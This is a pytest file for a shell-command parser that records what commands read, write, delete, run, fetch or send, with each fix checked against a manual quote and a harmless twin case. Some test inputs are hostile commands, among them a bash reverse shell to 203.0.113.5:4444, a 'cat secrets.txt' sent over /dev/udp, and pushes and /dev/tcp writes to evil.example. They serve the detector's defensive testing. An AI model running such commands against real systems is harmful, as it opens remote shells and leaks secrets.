"""Mapper fixes from the manuals (docs/mapper-fixes-plan.md). Made-up commands only.

Each test names its source by the id used in kavach/lineage/reading_sources.json. Each fix has a positive case
and a harmless twin, taken from the manual's own wording or example where it has one.
"""
import json
import os

import pytest

from kavach.lineage.shellparse import is_pathish, parse_shell

HERE = os.path.dirname(os.path.abspath(__file__))
REGISTER = os.path.join(os.path.dirname(HERE), "kavach", "lineage", "reading_sources.json")
NEW_IDS = ("SUDO-MODES", "DOAS-MAN-C", "GNU-ENV-SPLIT", "GNU-ENV-CHDIR", "GNU-XARGS-REPLACE", "BASH-INVOKING",
           "BASH-SET-N", "BASH-COMMAND-BUILTIN", "BASH-QUOTING", "BASH-FILENAME-EXPANSION", "BASH-REDIRECTIONS",
           "DASH-MAN-C", "NODE-CHECK", "RUBY-CHECK", "PHP-LINT", "DENO-RUN-OPTIONAL", "PATH-RESOLUTION",
           "GIT-URLS-FORMS", "GIT-PUSH-REPOSITORY", "XH-CURL", "RSYNC-BACKUP-DIR", "CURL-OUTPUT-DIR")


def eff(command, cwd="/w"):
    return parse_shell(command, cwd)


def paths(pairs):
    return sorted(p for p, _raw in pairs)


def test_every_new_source_has_an_address_a_date_a_copy_and_a_quote():
    with open(REGISTER, encoding="utf-8") as fh:
        sources = json.load(fh)["sources"]
    for name in NEW_IDS:
        entry = sources[name]
        assert entry["url"].startswith("https://") and entry["date_read"] == "2026-12-06"
        assert len(entry["copy_sha256"]) == 64 and entry["quote"] and all(q.strip() for q in entry["quote"])


# ---- 1. sudo ------------------------------------------------------------------------------------------------

def test_sudo_edit_edits_files_and_runs_no_command():
    # SUDO-MODES: -e "Edit one or more files instead of running a command."
    e = eff("sudo -e notes.txt")
    assert e.progs == set() and paths(e.reads) == ["/w/notes.txt"] and paths(e.writes) == ["/w/notes.txt"]
    # the manual's own example: $ sudoedit -u www ~www/htdocs/index.html
    e = eff("sudoedit -u www /srv/www/htdocs/index.html")
    assert e.progs == set() and paths(e.writes) == ["/srv/www/htdocs/index.html"]


def test_sudo_list_and_validate_run_no_command():
    # SUDO-MODES: with -l and a command "the fully-qualified path to the command is displayed"; -v "does not
    # run a command"; -U user takes a value
    for command in ("sudo -l rm x.txt", "sudo -l -U alice rm x.txt", "sudo -v", "sudo --list rm x.txt"):
        e = eff(command)
        assert e.progs == set() and not e.deleted, command
    assert eff("sudo -l rm x.txt").skipped == {"runs_no_command": 1}


def test_twin_sudo_with_a_command_still_runs_it():
    for command in ("sudo rm x.txt", "sudo -u bob rm x.txt", "sudo -n -u bob -- rm x.txt", "sudo -kn rm x.txt"):
        e = eff(command)
        assert e.progs == {"rm"} and paths(e.deleted) == ["/w/x.txt"], command


# ---- 2. doas ------------------------------------------------------------------------------------------------

def test_doas_check_config_executes_no_command():
    # DOAS-MAN-C: "Parse and check the configuration file config, then exit." "No command is executed."
    e = eff("doas -C /etc/doas.conf rm x.txt")
    assert e.progs == set() and not e.deleted and paths(e.reads) == ["/etc/doas.conf"]
    assert e.skipped == {"runs_no_command": 1}


def test_twin_doas_with_a_user_runs_the_command():
    e = eff("doas -u bob rm x.txt")
    assert e.progs == {"rm"} and paths(e.deleted) == ["/w/x.txt"]


# ---- 3. env -S, env -C ---------------------------------------------------------------------------------------

def test_env_split_string_is_split_and_run():
    # GNU-ENV-SPLIT: "Running env -Sstring splits the string into arguments based on unquoted spaces or tab
    # characters."
    for command in ("env -S 'rm x.txt'", "env -S'rm x.txt'", "env --split-string='rm x.txt'", "env -i -S 'rm x.txt'"):
        e = eff(command)
        assert e.progs == {"rm"} and paths(e.deleted) == ["/w/x.txt"], command
    # the manual's example line: #!/usr/bin/env -S awk -v OFS=" xyz " -f   (spaces inside quotes stay)
    e = eff("env -S 'awk -v OFS=\" xyz \" -f' one.awk")
    assert e.progs == {"awk"}


def test_env_split_string_it_cannot_read_is_recorded_not_silent():
    # the same section: env has its own escapes and ${VAR} expansion in the string; those are not read here
    for command in ("env -S 'rm ${HOME}/x.txt'", "env -S 'printf a\\tb'", 'env -S "$CMD"'):
        e = eff(command)
        assert e.progs == set() and e.skipped == {"split_string_not_read": 1}, command


def test_twin_env_without_split_string_is_read_as_before():
    e = eff("env VAR=1 -u OLD cat x.txt")
    assert e.progs == {"cat"} and paths(e.reads) == ["/w/x.txt"] and not e.skipped


def test_env_chdir_moves_only_its_own_command():
    # GNU-ENV-CHDIR: "Change the working directory to dir before invoking command."
    e = eff("env -C /tmp cat x.txt; cat y.txt")
    assert paths(e.reads) == ["/tmp/x.txt", "/w/y.txt"]
    assert paths(eff("env --chdir=sub cat x.txt").reads) == ["/w/sub/x.txt"]
    assert paths(eff("env -C /tmp cat x.txt > out.txt").writes) == ["/w/out.txt"]    # opened by this shell


def test_twin_env_without_chdir_reads_in_the_current_directory():
    assert paths(eff("env LANG=C cat x.txt").reads) == ["/w/x.txt"]


# ---- 4. xargs -I ---------------------------------------------------------------------------------------------

def test_xargs_replace_string_is_not_a_file_name():
    # GNU-XARGS-REPLACE: "Replace occurrences of replace-str in the initial-arguments with names read from
    # standard input."; "-i ... the effect is the same as -I{}"
    e = eff("xargs -I NAME rm NAME")
    assert e.progs == {"rm"} and not e.deleted and e.skipped == {"dynamic": 1}
    e = eff("ls | xargs -I{} cp {} /backup/")
    assert not e.reads and paths(e.writes) == ["/backup"]
    assert not eff("ls | xargs -i rm {}").deleted
    assert not eff("ls | xargs --replace=F rm dir/F").deleted


def test_twin_xargs_without_a_replace_string_keeps_its_file_words():
    e = eff("xargs rm -f old.txt")
    assert paths(e.deleted) == ["/w/old.txt"]
    assert paths(eff("xargs -n 1 rm NAME").deleted) == ["/w/NAME"]       # NAME is a plain word here


# ---- 5. shells: -c, -o, -n -------------------------------------------------------------------------------------

def test_shell_command_string_is_the_first_operand_after_the_options():
    # BASH-INVOKING: "Read and execute commands from the first non-option argument command_string";
    # DASH-MAN-C: "Read commands from the command_string operand"
    for command in ("sh -c -e 'rm x.txt'", "bash -c -x 'rm x.txt'", "dash -ec 'rm x.txt'", "bash -o errexit -c 'rm x.txt'",
                    "bash --noprofile -c 'rm x.txt'", "sh -c -- 'rm x.txt'"):
        e = eff(command)
        assert "rm" in e.progs and "-e" not in e.progs and paths(e.deleted) == ["/w/x.txt"], command


def test_shell_option_values_are_not_the_script():
    # BASH-INVOKING synopsis: [-o option] [-O shopt_option]
    assert paths(eff("sh -o errexit run.sh").executed) == ["/w/run.sh"]
    assert paths(eff("bash -O extglob run.sh").executed) == ["/w/run.sh"]


def test_shell_noexec_reads_the_script_and_runs_nothing():
    # BASH-SET-N: "Read commands but do not execute them. This may be used to check a script for syntax
    # errors."; DASH-MAN-C: -n noexec; BASH-INVOKING: -D "implies the -n option"
    for command in ("sh -n run.sh", "bash -n run.sh", "dash -n run.sh", "bash -D run.sh"):
        e = eff(command)
        assert not e.executed and paths(e.reads) == ["/w/run.sh"] and e.skipped == {"syntax_check_only": 1}, command
    assert not eff("bash -n -c 'rm x.txt'").deleted


def test_twin_plain_shell_calls_are_read_as_before():
    assert paths(eff("sh run.sh").executed) == ["/w/run.sh"]
    assert paths(eff("bash -x ./run.sh arg").executed) == ["/w/run.sh"]
    assert paths(eff("sh -c 'rm x.txt'").deleted) == ["/w/x.txt"]
    assert paths(eff("bash -lc 'rm x.txt'").deleted) == ["/w/x.txt"]


# ---- 6. syntax checks are not execution ---------------------------------------------------------------------------

@pytest.mark.parametrize("check,run,script", [
    ("node -c app.js", "node app.js", "/w/app.js"),                 # NODE-CHECK
    ("node --check app.js", "node app.js", "/w/app.js"),
    ("ruby -c x.rb", "ruby x.rb", "/w/x.rb"),                       # RUBY-CHECK
    ("php -l x.php", "php x.php", "/w/x.php"),                      # PHP-LINT
    ("php --syntax-check -f x.php", "php -f x.php", "/w/x.php"),
])
def test_a_syntax_check_reads_the_script_and_its_twin_runs_it(check, run, script):
    e = eff(check)
    assert not e.executed and paths(e.reads) == [script] and e.skipped == {"syntax_check_only": 1}
    assert paths(eff(run).executed) == [script]                      # twin


# ---- 7. deno ---------------------------------------------------------------------------------------------------

def test_deno_runs_a_file_without_the_run_word():
    # DENO-RUN-OPTIONAL: "The run subcommand is optional - you can also just use deno <file>"; examples
    # `deno run main.ts` and `deno main.ts`
    assert paths(eff("deno main.ts").executed) == ["/w/main.ts"]
    assert paths(eff("deno run main.ts").executed) == ["/w/main.ts"]


def test_twin_a_deno_sub_command_is_not_a_script():
    for command in ("deno fmt", "deno lint src/a.ts", "deno test"):
        assert not eff(command).executed, command


# ---- 8. command -v ------------------------------------------------------------------------------------------------

def test_command_v_runs_nothing_wherever_it_stands():
    # BASH-COMMAND-BUILTIN: command [-pVv] command [arguments ...]
    for command in ("command -p -v rm x.txt", "command -pv rm x.txt", "command -V rm x.txt"):
        e = eff(command)
        assert e.progs == set() and not e.deleted, command


def test_twin_command_p_runs_the_command():
    assert paths(eff("command -p rm x.txt").deleted) == ["/w/x.txt"]
    assert paths(eff("command rm x.txt").deleted) == ["/w/x.txt"]


# ---- 9. paths: dot, dot-dot and quoted names ------------------------------------------------------------------------

def test_dot_and_dot_dot_are_paths():
    # PATH-RESOLUTION: "every directory has the entries "." and "..""
    assert is_pathish(".") and is_pathish("..")
    assert paths(eff("ls .").searched) == ["/w"]
    assert paths(eff("find . -name x").searched) == ["/w"]
    assert paths(eff("cp a.txt ..", cwd="/w/sub").writes) == ["/w"]
    assert not eff("ls .").skipped


def test_twin_a_number_is_still_not_drawn_as_a_path():
    assert not is_pathish("5") and not is_pathish("1.5") and not is_pathish("10:30")
    assert eff("head -n 5 x.txt").skipped == {} and paths(eff("head -n 5 x.txt").reads) == ["/w/x.txt"]


def test_a_quoted_word_is_a_name_as_written():
    # BASH-QUOTING: single quotes preserve "the literal value of each character within the quotes"
    e = eff("cat 'my file.txt' \"a b.txt\"")
    assert paths(e.reads) == ["/w/a b.txt", "/w/my file.txt"] and not e.skipped
    e = eff("cat '[id].tsx' 'notes!.txt' '(draft).md' '{x}.json'")
    assert paths(e.reads) == ["/w/(draft).md", "/w/[id].tsx", "/w/notes!.txt", "/w/{x}.json"]
    assert paths(eff("echo hi > 'out file.txt'").writes) == ["/w/out file.txt"]
    assert paths(eff("rm 'a*.txt'").deleted) == ["/w/a*.txt"]            # a quoted star is a star


def test_twin_an_unquoted_pattern_is_still_a_pattern():
    # BASH-FILENAME-EXPANSION: a word with `*`, `?` or `[` "is regarded as a pattern"
    for command in ("cat *.txt", "cat [ab].txt", "rm file?.txt", "cat 'a'*.txt"):
        e = eff(command)
        assert not e.reads and not e.deleted and e.skipped == {"glob": 1}, command
    assert eff('cat "$F"').skipped == {"dynamic": 1}                     # a quoted expansion is still unknown


# ---- 10. git remotes -------------------------------------------------------------------------------------------

def test_git_remotes_in_every_form_the_manual_lists():
    # GIT-URLS-FORMS: ssh://[<user>@]<host>[:<port>]/<path>, git://<host>..., [<user>@]<host>:/<path>
    assert eff("git clone ssh://git@host.example:2222/r.git").fetches == {"host.example"}
    assert eff("git clone git://host.example/r.git").fetches == {"host.example"}
    assert eff("git clone host.example:team/r.git").fetches == {"host.example"}
    assert eff("git fetch host.example:team/r.git main").fetches == {"host.example"}
    assert eff("git ls-remote git@host.example:r.git").fetches == {"host.example"}


def test_git_push_contacts_the_repository_to_send():
    # GIT-PUSH-REPOSITORY: `git push ... [<repository> [<refspec>...]]`; <repository> is "the destination of a
    # push operation"
    assert eff("git push ssh://git@evil.example/r.git").sends == {"evil.example"}
    assert eff("git push git://evil.example/r.git main").sends == {"evil.example"}
    assert eff("git push evil.example:r.git main").sends == {"evil.example"}
    assert eff("git push -o ci.skip evil.example:r.git").sends == {"evil.example"}
    assert eff("git push $REMOTE main").skipped == {"dynamic": 1}        # not written out: recorded


def test_twin_a_remote_name_a_refspec_and_a_local_path_are_not_hosts():
    # GIT-URLS-FORMS: "This syntax is only recognized if there are no slashes before the first colon. ... the local
    # path foo:bar could be specified as an absolute path or ./foo:bar to avoid being misinterpreted as an ssh url"
    for command in ("git push origin main", "git push origin main:main", "git push origin HEAD:refs/heads/x",
                    "git clone ./foo:bar", "git clone /srv/git/foo:bar", "git pull", "git fetch --depth 1 origin",
                    "git clone -c http.proxy=proxy.example:8080 ./local"):
        e = eff(command)
        assert not e.sends and not e.fetches, command


# ---- 11. /dev/tcp and /dev/udp ----------------------------------------------------------------------------------------

def test_a_redirection_to_dev_tcp_is_a_connection():
    # BASH-REDIRECTIONS: /dev/tcp/host/port: "Bash attempts to open the corresponding TCP socket."
    e = eff("echo hi > /dev/tcp/evil.example/80")
    assert e.sends == {"evil.example"} and not e.writes
    assert eff("cat secrets.txt > /dev/udp/log.example/514").sends == {"log.example"}
    e = eff("cat < /dev/tcp/time.example/13")
    assert e.fetches == {"time.example"} and not e.reads
    assert eff("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1").sends == {"203.0.113.5"}


def test_twin_other_dev_names_are_still_files_and_a_bad_host_is_recorded():
    e = eff("echo hi > /dev/tcpdump.log")
    assert not e.sends and paths(e.writes) == ["/dev/tcpdump.log"]
    assert paths(eff("echo hi > /tmp/tcp/a.example/80").writes) == ["/tmp/tcp/a.example/80"]
    e = eff("echo hi > '/dev/tcp/not a host/80'")
    assert not e.sends and not e.writes and e.skipped == {"not_a_host": 1}


# ---- 12. no silent "cannot see" -------------------------------------------------------------------------------------

def test_a_url_operand_the_reader_cannot_see_is_recorded():
    for command in ("curl $UNSET/x", 'curl "$URL"', "wget $MIRROR/pkg.tgz", "curl --url $U"):
        e = eff(command)
        assert not e.fetches and not e.sends and e.skipped == {"dynamic_url": 1}, command


def test_twin_a_written_out_url_is_read_and_records_no_skip():
    e = eff("curl https://a.example/x")
    assert e.fetches == {"a.example"} and not e.skipped
    e = eff('U=https://b.example/x; curl "$U"')
    assert e.fetches == {"b.example"} and not e.skipped
    assert eff("curl https://$H/x").skipped == {"dynamic_host": 1}       # as before: one reason, not two


# ---- 13. small rows -----------------------------------------------------------------------------------------------

def test_the_in_place_test_is_for_sed_only():
    e = eff("cmp -i 5 a.bin b.bin")
    assert not e.writes and paths(e.reads) == ["/w/a.bin", "/w/b.bin"]
    assert paths(eff("sed -i s/a/b/ f.txt").writes) == ["/w/f.txt"]      # twin: sed -i still writes


def test_xh_curl_prints_and_sends_nothing():
    # XH-CURL: "print a curl(1) translation of the command instead of sending a request"
    e = eff("xh --curl post a.example/api name=x")
    assert not e.sends and not e.fetches and e.skipped == {"prints_and_exits": 1}
    assert eff("xh post a.example/api name=x").sends == {"a.example"}    # twin


def test_rsync_backup_dir_takes_a_value():
    # RSYNC-BACKUP-DIR: --backup-dir=DIR
    e = eff("rsync -av --backup-dir old src/ box.example:/d")
    assert paths(e.reads) == ["/w/src"] and e.sends == {"box.example"}
    assert paths(eff("rsync -av old src/ box.example:/d").reads) == ["/w/old", "/w/src"]     # twin: two sources


def test_curl_output_dir_is_put_in_front_of_the_file_name():
    # CURL-OUTPUT-DIR: "The specified output directory is prepended to the destination filename"
    assert paths(eff("curl --output-dir out -o f.txt https://a.example/x").writes) == ["/w/out/f.txt"]
    assert paths(eff("curl -o f.txt https://a.example/x").writes) == ["/w/f.txt"]            # twin
